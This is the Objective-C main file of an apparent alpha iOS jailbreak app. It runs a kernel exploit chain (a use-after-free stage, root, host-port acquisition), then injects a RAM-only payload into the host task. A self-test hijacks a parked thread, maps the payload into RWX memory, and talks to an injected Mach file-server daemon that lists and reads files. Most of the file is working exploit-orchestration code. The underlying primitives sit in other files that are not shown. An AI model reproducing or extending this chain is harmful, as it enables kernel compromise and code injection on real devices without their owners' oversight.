// main.m — launcher app (alpha). Three phases, all logged on screen:
//   1. kernel chain: jb_stage_kernel -> jb_root -> jb_stage_host_port ->
//      jb_ram_only(host). With the 86916 trigger FILLed this stops at
//      stage's -41 (clean refusal, nothing written).
//   2. self-test path (no kernel exploit needed): run the SAME loader +
//      RAM daemon in OUR OWN task, served over the JB_SLOT_SRV special
//      port. This exercises RWX protect (-15 probe), segment mapping,
//      rebase/bind against the app's own dyld images, mod_inits and the
//      mach_msg file server — 90% of the engine, zero kernel risk (a
//      failure here is an app crash, never a panic).
//   3. report: status page, daemon errors, directory listing.
//
// The launcher target is arm64 ONLY (jb_main.c writes arm64 thread state
// directly; arm64e's opaque struct must not compile here).
#import <UIKit/UIKit.h>
#import <pthread.h>
#import <dispatch/dispatch.h>
#include <mach/thread_status.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include "jb_proto.h"

extern void jb_ram_only_hint(thread_act_t victim, int self_mode);

static UITextView *g_log;
static volatile uint64_t g_park_task;
static int g_ran;
static char g_logf[1024];
static pthread_mutex_t g_logmtx = PTHREAD_MUTEX_INITIALIZER;

static void tlog(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof buf, fmt, ap);
    va_end(ap);
    // persist: the screen dies with a crash, the file survives it
    pthread_mutex_lock(&g_logmtx);
    if (g_logf[0]) {
        FILE *f = fopen(g_logf, "a");
        if (f) {
            fwrite(buf, 1, strlen(buf), f);
            fflush(f);
            fsync(fileno(f));
            fclose(f);
        }
    }
    pthread_mutex_unlock(&g_logmtx);
    NSString *s = [NSString stringWithUTF8String:buf];
    dispatch_async(dispatch_get_main_queue(), ^{
        if (!g_log) return;
        g_log.text = [g_log.text stringByAppendingString:s];
        [g_log scrollRangeToVisible:NSMakeRange(g_log.text.length, 0)];
    });
}

/* sacrificial thread: parked in mach_msg so it is a valid hijack victim
 * (SM_SHARED pc) without touching the UI thread. The receive MUST have a
 * timeout: a thread blocked in an infinite mach_msg wait cannot be moved
 * by thread_set_state, because it never returns from the kernel trap. */
static void *park_thread(void *arg)
{
    (void)arg;
    mach_port_t p = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p)
            != KERN_SUCCESS)
        return NULL;
    g_park_task = (uint64_t)(uintptr_t)pthread_mach_thread_np(pthread_self());
    struct { mach_msg_header_t h; } m;
    for (;;)
        mach_msg(&m.h, MACH_RCV_MSG, 0, sizeof m, p,
                 100, MACH_PORT_NULL);   // 100 ms, then loop
    return NULL;
}

/* ---- one request/reply round trip ----------------------------------- */
static kern_return_t rpc(mach_port_t srv, uint32_t op, const char *path,
                         uint64_t off, uint32_t len,
                         void *out, uint32_t outcap, uint32_t *out_len,
                         uint64_t *total)
{
    if (out_len) *out_len = 0;
    if (total) *total = 0;
    mach_port_t rcv = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcv))
        return KERN_FAILURE;
    if (mach_port_insert_right(mach_task_self(), rcv, rcv,
                               MACH_MSG_TYPE_MAKE_SEND)) {
        mach_port_destroy(mach_task_self(), rcv);
        return KERN_FAILURE;
    }

    union { mach_msg_header_t h; uint8_t raw[2048]; } *req = calloc(1, sizeof *req);
    union { struct jb_rep_hdr h; uint8_t raw[sizeof(struct jb_rep_hdr) + 4096]; } *rep
        = calloc(1, sizeof *rep);
    if (!req || !rep) {
        free(req); free(rep);
        mach_port_destroy(mach_task_self(), rcv);
        return KERN_RESOURCE_SHORTAGE;
    }

    struct jb_req_hdr *q = (struct jb_req_hdr *)(void *)req;
    q->head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0)
                        | MACH_MSGH_BITS_COMPLEX;
    q->head.msgh_remote_port = srv;
    q->head.msgh_size = (mach_msg_size_t)sizeof *q;
    q->body.msgh_descriptor_count = 1;
    q->reply.name = rcv;
    // Give the daemon a SEND right to our receive port (COPY_SEND keeps
    // our receive right here, so the reply can arrive). disposition tells
    // the kernel what to copy; type is the right the receiver gets.
    q->reply.disposition = MACH_MSG_TYPE_COPY_SEND;
#ifndef MACH_MSG_TYPE_PORT_SEND
#define MACH_MSG_TYPE_PORT_SEND MACH_MSG_TYPE_MOVE_SEND
#endif
    q->reply.type = MACH_MSG_TYPE_PORT_SEND;
    q->op = op;
    q->offset = off;
    q->len = len;
    size_t pl = path ? strlen(path) : 0;
    if (pl >= sizeof q->path) pl = sizeof q->path - 1;
    memcpy(q->path, path ? path : "", pl);
    q->path_len = (uint32_t)pl;

    kern_return_t kr = KERN_SUCCESS;
    if (mach_msg(&q->head, MACH_SEND_MSG, q->head.msgh_size, 0,
                 MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL))
        kr = KERN_FAILURE;
    else if (mach_msg(&rep->h.head, MACH_RCV_MSG, 0, sizeof *rep, rcv,
                      5000, MACH_PORT_NULL))
        kr = MACH_RCV_TIMED_OUT;
    else {
        kr = rep->h.status;
        uint32_t n = rep->h.data_len;
        if (n > 4096) n = 4096;
        if (total) *total = rep->h.total;
        if (out && outcap) {
            if (n > outcap) n = outcap;
            memcpy(out, rep->raw + sizeof rep->h, n);
        }
        if (out_len) *out_len = n;
    }
    free(req);
    free(rep);
    mach_port_destroy(mach_task_self(), rcv);
    return kr;
}

/* ---- phases ---------------------------------------------------------- */
static NSData *load_payload(void)
{
    NSString *p = [[NSBundle mainBundle] pathForResource:@"payload" ofType:@"bin"];
    if (!p) { tlog("payload.bin missing\n"); return nil; }
    NSData *d = [NSData dataWithContentsOfFile:p];
    tlog("payload.bin: %lu bytes\n", (unsigned long)d.length);
    return d;
}

static void phase_chain(NSData *payload)
{
    struct jb_ctx c;
    memset(&c, 0, sizeof c);
    int rc = jb_stage_kernel(&c);
    tlog("stage_kernel: %d%s\n", rc, rc == -41 ? " (UAF FILL — см. jb_uaf.c)" : "");
    if (rc) return;

    rc = jb_root(&c);
    tlog("root: %d\n", rc);
    if (rc) return;

    task_t host = 0;
    rc = jb_stage_host_port(&host);
    tlog("host_port: %d\n", rc);
    if (rc) return;

    mach_vm_address_t st = 0;
    rc = jb_ram_only(host, payload.bytes, payload.length, &st);
    tlog("ram_only(host): %d\n", rc);
    if (rc) return;

    struct jb_status s;
    for (int i = 0; i < 500; i++) {
        usleep(10000);
        if (jb_status_get(host, st, &s)) continue;
        if (s.state == JB_ST_READY) {
            tlog("payload READY nodes=%u\n", s.nodes);
            break;
        }
        if (s.state == JB_ST_DEAD) {
            char why[201] = {0};
            vm_size_t got = 0;
            vm_read_overwrite(host, (vm_address_t)(st + 16), 200,
                              (vm_address_t)(uintptr_t)why, &got);
            why[200] = 0;
            tlog("payload DEAD err=%d note=%s\n", (int)(int32_t)s.error, why);
            return;
        }
    }
}

static volatile int g_watch_stop;
static void *watch_thread(void *arg)
{
    mach_vm_address_t st = (mach_vm_address_t)(uintptr_t)arg;
    struct jb_status s;
    uint32_t ls = 0xFFFFFFFFu, lg = 0xFFFFFFFFu;
    while (!g_watch_stop) {
        if (!jb_status_get(mach_task_self(), st, &s) &&
            (s.state != ls || s.nodes != lg)) {
            tlog("status=%u stage=0x%x err=%d\n",
                 s.state, s.nodes, (int)(int32_t)s.error);
            ls = s.state;
            lg = s.nodes;
        }
        usleep(20000);
    }
    return NULL;
}

static void phase_selftest(NSData *payload)
{
    pthread_t th;
    g_park_task = 0;
    if (pthread_create(&th, NULL, park_thread, NULL)) {
        tlog("park thread failed\n");
        return;
    }
    for (int i = 0; i < 100 && !g_park_task; i++) usleep(2000);
    if (!g_park_task) { tlog("park thread not ready\n"); return; }

    jb_ram_only_hint((thread_act_t)g_park_task, 1);
    mach_vm_address_t st = 0;
    int rc = jb_ram_only(mach_task_self(), payload.bytes, payload.length, &st);
    tlog("ram_only(self): %d\n", rc);
    if (rc) return;

    // where the hijacked thread is 100 ms later: entry with no status
    // update means it never executed (or was killed on the first fetch)
    usleep(100000);
    {
        arm_thread_state64_t vt;
        mach_msg_type_number_t vn = ARM_THREAD_STATE64_COUNT;
        if (!thread_get_state((thread_act_t)g_park_task, ARM_THREAD_STATE64,
                              (thread_state_t)&vt, &vn))
            tlog("victim pc=%llx sp=%llx x0=%llx\n",
                 (unsigned long long)vt.__pc,
                 (unsigned long long)vt.__sp,
                 (unsigned long long)vt.__x[0]);
    }

    struct jb_status s;
    memset(&s, 0, sizeof s);
    g_watch_stop = 0;
    pthread_t wt;
    int watch = pthread_create(&wt, NULL, watch_thread,
                               (void *)(uintptr_t)st) == 0;
    for (int i = 0; i < 500; i++) {
        usleep(10000);
        if (jb_status_get(mach_task_self(), st, &s)) continue;
        if (s.state == JB_ST_READY || s.state == JB_ST_DEAD) break;
    }
    g_watch_stop = 1;
    if (watch) pthread_join(wt, NULL);
    if (s.state == JB_ST_DEAD) {
        char why[201] = {0};
        vm_size_t got = 0;
        vm_read_overwrite(mach_task_self(), (vm_address_t)(st + 16), 200,
                          (vm_address_t)why, &got);
        why[200] = 0;
        tlog("payload DEAD err=%d note=%s\n", (int)(int32_t)s.error, why);
        return;
    }
    if (s.state != JB_ST_READY) {
        // status is magic-checked, so a zero here means the loader thread
        // never ran at all (or the page was never ours).
        tlog("payload timeout: magic=%08x state=%u err=%d nodes=%u\n",
             s.magic, s.state, (int)(int32_t)s.error, s.nodes);
        arm_thread_state64_t vt;
        mach_msg_type_number_t vn = ARM_THREAD_STATE64_COUNT;
        if (!thread_get_state((thread_act_t)g_park_task, ARM_THREAD_STATE64,
                              (thread_state_t)&vt, &vn))
            tlog("victim pc=%llx sp=%llx x0=%llx\n",
                 (unsigned long long)vt.__pc,
                 (unsigned long long)vt.__sp,
                 (unsigned long long)vt.__x[0]);
        return;
    }
    tlog("payload READY nodes=%u\n", s.nodes);

    mach_port_t srv = MACH_PORT_NULL;
    int slot = task_get_special_port(mach_task_self(), JB_SLOT_SRV, &srv);
    if (slot || !srv) {
        // Self-test fallback: we share the daemon's namespace, so the
        // receive-port NAME it published in the status page is directly
        // usable (a send right for it already exists here). This keeps
        // the alpha working even if slot 6 is refused on a given build.
        uint32_t nm = 0;
        vm_size_t got = 0;
        if (!vm_read_overwrite(mach_task_self(),
                               (vm_address_t)(st + JB_SRV_OFF),
                               sizeof nm, (vm_address_t)&nm, &got)
            && got == sizeof nm && nm) {
            srv = (mach_port_t)nm;
            tlog("special port %d refused (%d); using published name %u\n",
                 JB_SLOT_SRV, slot, nm);
        } else {
            tlog("no server port (slot kr=%d, name empty)\n", slot);
            return;
        }
    }

    char buf[4097];
    uint32_t n = 0;
    uint64_t total = 0;
    kern_return_t kr = rpc(srv, JB_OP_LISTDIR, "/", 0, 0, buf, 4096, &n, &total);
    tlog("LISTDIR rc=%d:\n%.*s", (int)kr, (int)n, buf);
    if (n >= 2) {
        char first[160];
        uint32_t k = 0;
        while (k < n - 1 && buf[k] != '\n' && k < sizeof first - 1) {
            first[k] = buf[k];
            k++;
        }
        first[k] = 0;
        kr = rpc(srv, JB_OP_READ, first, 0, 64, buf, 4096, &n, &total);
        tlog("READ %.40s rc=%d size=%llu:\n%.*s\n", first, (int)kr,
             (unsigned long long)total, (int)n, buf);
    }
}

static void run_all(void)
{
    if (g_ran) return;
    g_ran = 1;
    tlog("== run %s ==\n", __DATE__ " " __TIME__);
    NSData *payload = load_payload();
    if (!payload) return;
    phase_chain(payload);
    phase_selftest(payload);
    tlog("== done ==\n");
}

/* ---- UI -------------------------------------------------------------- */
@interface AppDelegate : UIResponder <UIApplicationDelegate>
@end

static UIWindow *g_win;

@implementation AppDelegate
- (BOOL)application:(UIApplication *)app
    didFinishLaunchingWithOptions:(NSDictionary *)opts
{
    (void)opts;

    // persistent breadcrumb: a crash kills the screen, not this file
    NSString *doc = [NSSearchPathForDirectoriesInDomains(
                        NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *lf = [doc stringByAppendingPathComponent:@"run.log"];
    strncpy(g_logf, [lf fileSystemRepresentation], sizeof g_logf - 1);
    g_logf[sizeof g_logf - 1] = 0;
    NSString *prev = [NSString stringWithContentsOfFile:lf
                                               encoding:NSUTF8StringEncoding
                                                  error:NULL];
    if (prev.length > 4000)
        prev = [prev substringFromIndex:prev.length - 4000];
    [[NSFileManager defaultManager] removeItemAtPath:lf error:NULL];

    g_win = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    UIViewController *vc = [UIViewController new];
    vc.view.backgroundColor = [UIColor blackColor];

    g_log = [[UITextView alloc] initWithFrame:vc.view.bounds];
    g_log.autoresizingMask = UIViewAutoresizingFlexibleWidth |
                             UIViewAutoresizingFlexibleHeight;
    g_log.backgroundColor = [UIColor blackColor];
    g_log.textColor = [UIColor greenColor];
    g_log.font = [UIFont fontWithName:@"Menlo" size:11];
    g_log.editable = NO;
    NSMutableString *head = [NSMutableString stringWithString:@"jb alpha\n"];
    if (prev.length)
        [head appendFormat:@"PREV RUN:\n%@\n----\n", prev];
    g_log.text = head;
    [vc.view addSubview:g_log];

    g_win.rootViewController = vc;
    [g_win makeKeyAndVisible];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        run_all();
    });
    return YES;
}
@end

int main(int argc, char **argv)
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, @"AppDelegate");
    }
}
